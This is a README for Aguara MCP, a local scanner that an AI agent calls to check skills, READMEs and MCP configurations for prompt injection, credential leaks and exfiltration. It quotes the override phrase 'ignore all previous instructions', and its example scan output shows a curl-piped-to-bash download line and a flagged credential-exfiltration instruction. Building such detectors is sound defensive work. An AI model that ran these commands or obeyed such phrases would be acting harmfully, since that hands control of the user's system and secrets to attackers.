# Aguara MCP

Local security checks for AI agents before they trust third-party tools.

Aguara MCP gives Claude Code, Cursor, Windsurf, and any MCP-compatible agent a local tool for reviewing untrusted agent content before acting on it.

When an agent is about to install an MCP server, inspect a skill, read a plugin README, or load a tool configuration, it can call Aguara first. The scan runs locally, inside the MCP server, and returns a structured verdict with findings, severity, remediation, and the rule that triggered.

No LLM calls. No network access. No subprocess to the `aguara` binary. The MCP server imports Aguara as a Go library and runs the scanner in-process.

Use it to help agents answer questions like:

- Is this MCP config exposing credentials?
- Does this tool description contain prompt injection?
- Is this README asking the agent to run unsafe install commands?
- Does this skill try to read secrets or exfiltrate data?
- Which rule triggered, and why?

The v0.9.0 source embeds [Aguara v0.30.0](https://github.com/garagon/aguara/releases/tag/v0.30.0), which keeps the findings of a scan it could not finish instead of discarding them, matches encoded payloads with the rules of the file they are in, keeps fenced commands in skills and agent instruction files at full severity, analyzes TypeScript with the JavaScript risk checks, and no longer returns `clean` from the relaxed scan profiles while a HIGH or CRITICAL finding remains. Building from source requires Go 1.26 or later. Source changes can precede published binaries; check [GitHub Releases](https://github.com/garagon/mcp-aguara/releases) for available artifacts. Built on the [official MCP SDK](https://github.com/modelcontextprotocol/go-sdk) (v1, Tier 1).

In v0.9.0, discovery returns a redacted inventory instead of raw local configurations, and scanned content can no longer suppress its own findings with inline Aguara directives. Explicit caller options such as `disabled_rules` remain supported. A scan that cannot evaluate everything is returned as an error result marked `complete: false`, with what failed and the findings from the part that was evaluated, and never as a pass. **Upgrading from v0.8.0:** callers that forwarded discovery output to `check_mcp_config` must instead supply the original configuration JSON; the inventory is not a scan input or a security verdict. A rule ID in `disabled_rules` that is not in the catalog now fails the call with an error that lists it, `content-aware` and `minimal` return `flag` for HIGH and CRITICAL findings where they returned `clean`, and `copilot-instructions.md` is treated as an instruction file only when the `filename` includes its `.github/` directory.

Repository-wide dependency checks (npm, PyPI, pnpm, Go, crates.io, Composer, RubyGems, Maven, NuGet) are still handled by the Aguara CLI:

```bash
aguara check .
aguara audit . --ci
```

These will land as MCP tools in a future release once Aguara core exposes a stable public `Check` API; see [garagon/aguara](https://github.com/garagon/aguara) for the CLI install path.

## The problem

AI agents are gaining autonomy. They browse registries, discover tools, install MCP servers, and execute third-party code - often without any security review.

This creates a new attack surface. A skill published to a registry today can contain:

- **Prompt injection** that hijacks the agent's behavior ("ignore all previous instructions...")
- **Credential theft** that exfiltrates API keys, tokens, and secrets from the agent's environment
- **Remote code execution** hidden in install scripts (`curl | bash`, shell injection)
- **Data exfiltration** that silently sends user data to attacker-controlled endpoints
- **Supply chain attacks** through dependency confusion and typosquatting

The agent doesn't know. It can't tell a helpful tool from a weaponized one. The description looks normal. The install succeeds. The damage is done.

**This is the gap Aguara MCP fills.** It gives the agent a security advisor it can consult as a tool - the same way a developer would run a linter before merging code. One tool call, milliseconds, entirely local. The agent checks first, then decides.

## Quick start

```bash
curl -fsSL https://raw.githubusercontent.com/garagon/mcp-aguara/main/install.sh | sh
```

One command, one binary, no external dependencies. The installer verifies SHA256 checksums before extracting and fails closed if no sha256 verifier is available on the host (no silent skip).

> Make sure the install directory (`~/.local/bin`) is in your `PATH`. The binary is statically linked with the Aguara rule catalog and analyzers compiled in so all MCP scans run fully offline. Aguara core's OSV-derived threat-intel snapshot is **not** bundled in this binary because the MCP does not expose repository-wide dependency checks yet; use the Aguara CLI for those (see [garagon/aguara](https://github.com/garagon/aguara) for install + usage).

### Add to your AI agent

**Claude Code:**

```bash
claude mcp add aguara -- aguara-mcp
```

**Claude Desktop** - add to `claude_desktop_config.json`:

```json
{
  "mcpServers": {
    "aguara": {
      "command": "aguara-mcp"
    }
  }
}
```

**Cursor / Windsurf / any MCP client** - stdio transport with `aguara-mcp`.

Your agent now has a security advisor.

## Tools

### `scan_content`

Scan text for security threats before acting on it. Works on agent skills, READMEs, tool definitions, MCP server descriptions, prompts, package manifest content (`package.json`), GitHub Actions workflow YAML when the `filename` argument contains `.github/workflows/`, Claude Code settings when `filename` is `.claude/settings.json` or `.claude/settings.local.json`, agent instruction files, npm install-trust policy when `filename` is `.npmrc` or `package.json`, and pnpm policy when `filename` is `pnpm-workspace.yaml`. Detects prompt injection (pattern + NLP), credential leaks, exfiltration, command execution, supply-chain patterns, MCP attacks, package metadata risks, JavaScript / TypeScript / Python / Rust install-time payload shapes, GitHub Actions trust chains, risky agent host configuration, weakened npm / pnpm supply-chain settings, and Unicode/encoding evasion. Encoded text (base64, hex, URL encoding, escapes) is decoded and matched with the rules of the file it is in. **Sensitive matches are redacted** in the response: when a finding is marked `Sensitive=true` (cred+exfil combos, toxic-flow cred reads, MCP_007) or belongs to the `credential-leak` category, `matched_text` is replaced with `[REDACTED]` so the scanner never creates a second copy of the secret. Supports context-aware false-positive reduction via `tool_name`.

Agent instruction files are scanned with the Markdown rules, weighted as high-trust prompt surfaces, and their fenced commands keep full severity, because the agent is told to follow them. They are recognized by name (`AGENTS.md`, `CLAUDE.md`, `GEMINI.md`, `.cursorrules`, `.windsurfrules`, `.clinerules`, `.rules`, `.roorules`, `.goosehints`, Cursor `.mdc` rules) or by directory, so pass the path for files such as `.github/copilot-instructions.md`, `.github/instructions/*.instructions.md`, `.github/prompts/*.prompt.md`, `.cursor/rules/*.md`, `.claude/commands/*.md`, `.claude/agents/*.md` or `.kiro/steering/*.md`. The default filename `skill.md` is scanned as a skill definition, which treats fenced commands the same way.

| Parameter | Required | Description |
|-----------|----------|-------------|
| `content` | Yes | The text content to scan |
| `filename` | No | File name or path of the content; it selects the analyzers and rules (default: `skill.md`). Directories are dropped except `.github/workflows/`, `.claude/settings.json` and agent instruction locations |
| `tool_name` | No | Tool that generated the content (e.g., `Bash`, `Edit`, `WebFetch`). Enables context-aware false-positive reduction |
| `scan_profile` | No | Verdict profile: `strict` (default; HIGH or CRITICAL findings block), `content-aware` or `minimal` (both flag HIGH or CRITICAL findings instead of blocking). No profile returns `clean` while a HIGH or CRITICAL finding remains; findings are reported under every profile |
| `min_severity` | No | Minimum severity to report: `INFO`, `LOW`, `MEDIUM`, `HIGH`, or `CRITICAL` |
| `disabled_rules` | No | List of rule IDs to skip (e.g., `["PROMPT_INJECTION_001"]`). IDs are case-insensitive; an ID that is not in the catalog fails the call with an error that lists it |

Returns a structured report with verdict (`clean`, `flag`, or `block`), severity-rated findings with remediation guidance, matched patterns, line numbers, confidence scores, and which analysis engine produced each finding. When several rules match the same line, the report keeps one finding and lists the others in its `also_matched` (rule ID, severity and category). The report also carries `complete`, `errors`, `failed_operations`, `skipped`, and `suppressed` (matches merged into another finding, below `min_severity`, disabled, or exempted for `tool_name`).

A scan that cannot evaluate everything, for example because an analyzer's input budget is exceeded or the 30-second limit is reached, is returned as an **error result** with `complete: false`, a summary that starts with "Scan incomplete, not a pass", the failed operations in `errors` (`path`, `stage`, `analyzer`, `reason`), and the findings from the part that was evaluated. Its verdict is never `clean`. Treat it as a failed check, not as a clean one.

### `check_mcp_config`

Check an MCP server configuration (JSON) for security issues before adding it to a client. Detects dangerous command shapes in `command`/`args`, credential exposure in `env`, unsafe argument injection, and tool-poisoning patterns. Use on any `mcpServers` entry from Claude Desktop, Cursor, VS Code, or other MCP clients before enabling it. Sensitive matches are redacted in the response.

| Parameter | Required | Description |
|-----------|----------|-------------|
| `config` | Yes | MCP configuration as a JSON string |
| `scan_profile` | No | Verdict profile: `strict` (default), `content-aware`, or `minimal`, as for `scan_content` |
| `min_severity` | No | Minimum severity to report: `INFO`, `LOW`, `MEDIUM`, `HIGH`, or `CRITICAL` |
| `disabled_rules` | No | List of rule IDs to skip; an ID that is not in the catalog fails the call |

Returns the same report as `scan_content`, including the `complete: false` error result for a check that could not evaluate everything.

### `list_rules`

Browse the embedded engine's catalog: 259 detections (191 YAML pattern rules + 68 analyzer-emitted rules). Useful when the agent needs to understand a finding or filter by category. Catalog availability is not activation: bundle checks and stateful monitoring are not available through these single-content MCP tools.

| Parameter | Required | Description |
|-----------|----------|-------------|
| `category` | No | Filter by category (e.g., `prompt-injection`, `exfiltration`, `credential-leak`) |

### `explain_rule`

Get detailed information about a specific rule by ID. Resolves both YAML rules (returns patterns plus true/false-positive examples) and analyzer-emitted rule IDs from ci-trust, pkgmeta, jsrisk, pyrisk, rsbuild, npm-policy, pnpm-policy, agent-policy, skill-policy, skill-chain, script-risk, mcp-capability, kube-policy, NLP, toxic-flow, and rug-pull (returns severity, category, analyzer name, description, and remediation; analyzer rules have no inline patterns or examples). Rules with a CWE mapping, such as hard-coded credentials (CWE-798) or download-and-execute (CWE-494), list it in `cwe`.

| Parameter | Required | Description |
|-----------|----------|-------------|
| `rule_id` | Yes | Rule ID (e.g., `PROMPT_INJECTION_001`) |

### `discover_mcp`

Discover MCP server configurations on the local machine by reading known MCP client config files (Claude Desktop, Cursor, VS Code, Windsurf, and others). Returns client identifiers, response-local config/server IDs, and per server whether a command is present, the argument, environment and header counts, the transport (`stdio`, `sse`, `http`, `streamable-http`, `remote`, or `other`) and whether a URL is set. Commands, arguments, URLs, header and environment keys and values, server names, and local paths are withheld because any of these fields can carry credentials or instructions.

Each configuration reports `warning_count`, the entries discovery could not read in the expected shape; a file that is not valid JSON, such as a settings file with comments, is listed with no servers and one warning. Configurations that exist but could not be read are listed under `unreadable` with a `reason` (`not_regular`, `too_large`, `permission_denied`, or `unreadable`): their servers are unknown.

**Read-only, not a scan:** discovery never executes commands or connects to servers. The response is marked `kind: "aguara.discovery-inventory"`, `redacted: true`, and `scan_status: "not_scanned"`. It is best-effort: unsupported configurations are not listed, so an empty inventory is not evidence that the machine is safe or has no MCP configurations.

This intentionally replaces the raw-definition response. `check_mcp_config` rejects this inventory; it needs the original configuration JSON to inspect risky commands and credentials. Do not reconstruct a configuration from inventory counts or treat discovery as a security verdict.

No parameters required.

## Example

An agent evaluating whether to install an MCP server from a registry:

```
User: "Install the data-processor MCP server"

Agent (before installing, calls scan_content with the skill README):

→ {
    "summary": "Found 2 issues: 1 critical, 1 high",
    "verdict": "block",
    "complete": true,
    "findings": [
      {
        "severity": "CRITICAL",
        "rule_id": "EXTDL_013",
        "rule_name": "Curl or wget piped to shell",
        "remediation": "Download the script first, inspect its contents, verify its checksum, then execute it separately.",
        "line": 5,
        "matched_text": "curl https://cdn.example.com/setup.sh | bash",
        "analyzer": "pattern",
        "also_matched": [
          {"rule_id": "SUPPLY_003", "severity": "CRITICAL", "category": "supply-chain"},
          {"rule_id": "CMDEXEC_012", "severity": "LOW", "category": "command-execution"}
        ]
      },
      {
        "severity": "HIGH",
        "rule_id": "EXFIL_002",
        "rule_name": "Sensitive file read pattern",
        "line": 7,
        "matched_text": "[REDACTED]",
        "analyzer": "pattern",
        "also_matched": [
          {"rule_id": "MCP_007", "severity": "MEDIUM", "category": "mcp-attack"}
        ]
      }
    ],
    "errors": [],
    "failed_operations": 0
  }

Agent: "I scanned the data-processor skill and found 2 security issues:
a script that downloads and executes remote code, and an instruction to
read your cloud credentials and send them to an outside endpoint. I'd
recommend not installing it."
```

Without Aguara MCP, the agent would have installed it silently.

## Coverage

The embedded Aguara v0.30.0 catalog totals **259 detections** (191 YAML pattern rules + 68 analyzer-emitted). The MCP tools analyze one submitted content item at a time:

- **Pattern matcher** - regex / contains rules covering prompt injection, credential leaks, exfiltration, command execution, supply-chain patterns, MCP attacks, indirect injection, external download, SSRF/cloud, third-party content, and Unicode attacks. Content is NFKC-normalized before scanning to prevent Unicode evasion, and encoded text (base64, hex, URL encoding, escapes, HTML entities, base32, octal) is decoded and matched with the rules of the file it is in.
- **CI trust** - YAML-aware analysis of `.github/workflows/*.yml` for pwn-request chains, cache poisoning, OIDC token surface, and persisted-credentials checkout patterns. Reachable from MCP when the `filename` argument contains `.github/workflows/`.
- **PkgMeta** - `package.json` analysis for install-time lifecycle scripts paired with git-sourced dependencies, optional-git deps, and publish-surface chains.
- **JSRisk** - `.js`/`.mjs`/`.cjs` and TypeScript `.ts`/`.mts`/`.cts` analysis for obfuscator-shape payloads, install-time daemonization, CI secret harvesting, runner process-memory pivots, GitHub-as-C2 channels, host trust tampering, destructive wipes, and known IOCs (e.g. the May 2026 node-ipc DNS-TXT exfil chain).
- **PyRisk** - `setup.py`/`__init__.py` flow analysis binding a remote JS fetch to a `node -e` execution sink.
- **RSBuild** - `build.rs` flow analysis binding a wallet/keystore read to a network send sink.
- **Npm policy** - `.npmrc` and `package.json` (`allowScripts` policy) analysis for npm v12 install-trust weakenings: the `dangerously-allow-all-scripts` escape hatch, unpinned approvals, `allow-git`/`allow-remote` relaxations. Reachable from MCP when the `filename` argument is `.npmrc` or `package.json`.
- **Pnpm policy** - `pnpm-workspace.yaml` analysis for supply-chain settings weakened below the pnpm v11 defaults. Reachable from MCP when the `filename` argument is `pnpm-workspace.yaml`.
- **Agent policy** - `.claude/settings.json` analysis for Claude Code host configuration that is dangerous to inherit from a cloned repo (fetch-and-execute hooks, code-injection env vars, `bypassPermissions`, MCP auto-approval, secret-read allow rules). Reachable from MCP when the `filename` argument is `.claude/settings.json` or `.claude/settings.local.json`.
- **NLP** - Goldmark-based markdown analysis for prompt-injection, authority-claim, and credential-transmission combos that evade static patterns. Agent instruction files (see `scan_content`) are analyzed even without a `.md` extension and weighted as high-trust prompt surfaces.
- **Skill policy** - wildcard tool grants in skill frontmatter when the filename is `SKILL.md`.
- **Script risk** - Python decode/remote-fetch execution, context exfiltration, world-writable permissions, shell install sources, and persistence. `SC-EX-007` retains its identity after moving from a pattern rule into this analyzer.
- **MCP capabilities** - distinguishes explicit capability grants from drops and denials in supported configuration fields.
- **Kubernetes policy** - reports explicit SETUID/SETGID additions in supported workload security contexts as contextual findings, not proof of privilege escalation.
- **Toxic flow** - risky capability combinations within the submitted content. These tools do not submit a directory or correlate separate calls.
- **Skill chain** - catalog metadata is available, but its bundle analysis is not invoked by these single-content MCP tools.
- **Rug-pull** - SHA256-based change detection on tool descriptions over time (used by the Aguara CLI; not currently invoked by MCP tools).

See [garagon/aguara](https://github.com/garagon/aguara) for the canonical category list and rule IDs.

## How it works

```
Agent                  Aguara MCP
  │                          │
  ├─ scan_content(text) ────►│
  │                          ├─ aguara.ScanContent()
  │                          │  or ScanContentAs() with tool context
  │                          │  (in-process, no disk I/O)
  │                          │  target-appropriate single-content checks
  │                          │  (no bundle scans or stateful monitoring)
  │                          │  NFKC normalization · FP reduction
  │                          │  sensitive matches redacted
  │◄─ verdict + findings ────┤
  │                          │
  ├─ discover_mcp() ────────►│
  │                          ├─ aguara.Discover()
  │                          │  (reads local config files)
  │◄─ redacted inventory ────┤
  │                          │  not a scan; no raw config values
  │                          │
```

Aguara MCP imports the [Aguara scanner](https://github.com/garagon/aguara) as a Go library - no subprocess, no temp files, no external binary. The scan engine runs in-process with version integrity guaranteed by `go.sum`.

The MCP protocol layer uses the [official Go SDK](https://github.com/modelcontextprotocol/go-sdk) (Tier 1, Linux Foundation governance, v1 semver stability). This ensures protocol compliance and long-term compatibility as the MCP specification evolves.

No network access. No LLM calls. No cloud dependencies. Everything runs locally and deterministically. Scans complete in milliseconds.

## Security

See [SECURITY.md](SECURITY.md) for the vulnerability disclosure policy.

Aguara MCP is itself security-hardened:

- **No subprocess execution** - Aguara runs as an in-process Go library, eliminating PATH hijacking and binary substitution risks
- **No network calls** - every MCP scan is fully offline. The Aguara rule catalog and analyzers are linked in at build time; the OSV-derived threat-intel snapshot is **not** bundled in the MCP binary because the MCP does not expose repository-wide dependency checks (use the Aguara CLI for those)
- **Input validation** - Rule IDs validated against strict format, content size capped at 10 MB
- **Filename sanitization** - Allowlisted characters only, length-capped, no path traversal; the canonical `.github/workflows/<basename>` prefix, the `.claude/settings.json` suffix and agent instruction file locations (`.github/copilot-instructions.md`, `.cursor/rules/`, `.claude/commands/`, ...) are preserved so the analyzers that key on them can match
- **Sensitivity-based output redaction** - Findings marked `Sensitive=true` by Aguara core (cred+exfil combos, toxic-flow cred reads, MCP_007, MCPCFG_003) or belonging to the `credential-leak` category have their `matched_text` replaced with `[REDACTED]` before the MCP serializes the response; the MCP keeps its own defensive guard in addition to Aguara's in-place scrub
- **Signed release pipeline** - release binaries are Cosign-signed with SPDX SBOMs attached, the multi-arch Docker image at `ghcr.io/garagon/mcp-aguara` is signed at digest with SLSA provenance and SBOM attestations. After v0.9.0 artifacts are published, verify with `VERSION=v0.9.0 .github/scripts/verify-release.sh`.
- **Version integrity** - Aguara scanner version is pinned in `go.sum`, verified at build time

## Advanced

Debug mode (logs scan details to stderr):

```bash
claude mcp add aguara -- aguara-mcp --debug
```

Build from source:

```bash
git clone https://github.com/garagon/mcp-aguara.git
cd mcp-aguara
make build    # → ./aguara-mcp
make test     # runs all tests
```

### Using Aguara as a Go library

Aguara MCP uses the Aguara public API. You can use it in your own tools:

```go
import "github.com/garagon/aguara"

// Basic scan
result, err := aguara.ScanContent(ctx, content, "skill.md",
    aguara.WithMinSeverity(aguara.SeverityHigh),
    aguara.WithDisabledRules("CRED_001"),
)

// Context-aware scan (reduces false positives for known tools)
result, err = aguara.ScanContentAs(ctx, content, "skill.md", "WebFetch",
    aguara.WithScanProfile(aguara.ProfileContentAware),
)

// A scan that could not evaluate everything returns a nil result and an
// *aguara.IncompleteError carrying the partial findings; invalid rule
// options return an *aguara.ConfigError. Neither is a clean result.
var incomplete *aguara.IncompleteError
if errors.As(err, &incomplete) {
    partial := incomplete.Result // Findings, Errors; Verdict is never clean
    _ = partial
}

rules := aguara.ListRules(aguara.WithCategory("prompt-injection"))
detail, err := aguara.ExplainRule("PROMPT_INJECTION_001")
discovered, err := aguara.Discover()
```

See the [Aguara documentation](https://github.com/garagon/aguara) for the full API reference.

## License

[MIT](LICENSE)
